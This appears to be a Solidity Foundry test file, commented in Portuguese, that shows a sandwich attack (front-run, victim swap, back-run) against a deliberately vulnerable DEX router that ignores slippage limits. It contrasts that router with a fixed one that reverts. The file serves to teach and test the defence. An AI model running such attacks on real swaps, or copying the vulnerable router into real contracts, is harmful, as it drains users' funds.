// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {console2} from "forge-std/Test.sol";
import {ProtocolFixture} from "./Fixture.sol";

/// @notice Sanduíche (front-running + back-running) contra uma troca pendente.
///         O atacante compra ANTES da vítima (subindo o preço) e vende DEPOIS.
///         Roda com: forge test --match-contract SandwichAttackTest -vvvv
contract SandwichAttackTest is ProtocolFixture {
    address victim = makeAddr("victim");
    address eve = makeAddr("eve");

    uint256 constant VICTIM_IN = 10_000e18;
    uint256 constant EVE_CAPITAL = 40_000e18;

    function setUp() public {
        setUpProtocol();
        fund(victim, VICTIM_IN, 0);
        fund(eve, EVE_CAPITAL, 0);
    }

    function _eveBuys() internal returns (uint256 gotB) {
        vm.prank(eve);
        gotB =
            routerVuln.swapExactTokensForTokens(EVE_CAPITAL, 0, address(tokenA), address(tokenB), eve, block.timestamp);
    }

    function _eveSellsAll() internal {
        uint256 b = tokenB.balanceOf(eve);
        vm.prank(eve);
        routerVuln.swapExactTokensForTokens(b, 0, address(tokenB), address(tokenA), eve, block.timestamp);
    }

    function test_SandwichStealsFromVictimOnVulnerableRouter() public {
        uint256 quoted = routerVuln.quote(address(tokenA), address(tokenB), VICTIM_IN);
        uint256 victimMin = (quoted * 98) / 100; // a vitima ACHA que esta protegida (2% de tolerancia)

        _eveBuys(); // 1) front-run

        vm.prank(victim); // 2) a troca da vitima executa a um preco pior; o roteador ignora o minimo
        uint256 got = routerVuln.swapExactTokensForTokens(
            VICTIM_IN, victimMin, address(tokenA), address(tokenB), victim, block.timestamp
        );

        _eveSellsAll(); // 3) back-run

        uint256 evePnl = tokenA.balanceOf(eve) - EVE_CAPITAL;
        console2.log("Vitima esperava (B):", quoted);
        console2.log("Vitima recebeu  (B):", got);
        console2.log("Lucro do atacante (A):", evePnl);

        assertLt(got, victimMin, "o roteador vulneravel ignorou o limite de slippage");
        assertGt(tokenA.balanceOf(eve), EVE_CAPITAL, "o atacante lucrou");
    }

    function test_SandwichRevertsOnFixedRouter() public {
        uint256 quoted = routerFixed.quote(address(tokenA), address(tokenB), VICTIM_IN);
        uint256 victimMin = (quoted * 98) / 100;

        _eveBuys(); // 1) front-run

        vm.prank(victim); // 2) a troca da vitima reverte: preco pior que o tolerado
        vm.expectRevert(bytes("slippage excedido"));
        routerFixed.swapExactTokensForTokens(
            VICTIM_IN, victimMin, address(tokenA), address(tokenB), victim, block.timestamp
        );

        _eveSellsAll(); // 3) o atacante desfaz a posicao sem ter extraido nada da vitima

        assertEq(tokenA.balanceOf(victim), VICTIM_IN, "a vitima nao perdeu nada");
        assertLt(tokenA.balanceOf(eve), EVE_CAPITAL, "o atacante so pagou taxas: prejuizo");
    }

    function test_FixedRouterRejectsExpiredDeadline() public {
        vm.prank(victim);
        vm.expectRevert(bytes("deadline expirado"));
        routerFixed.swapExactTokensForTokens(1e18, 0, address(tokenA), address(tokenB), victim, block.timestamp - 1);
    }
}
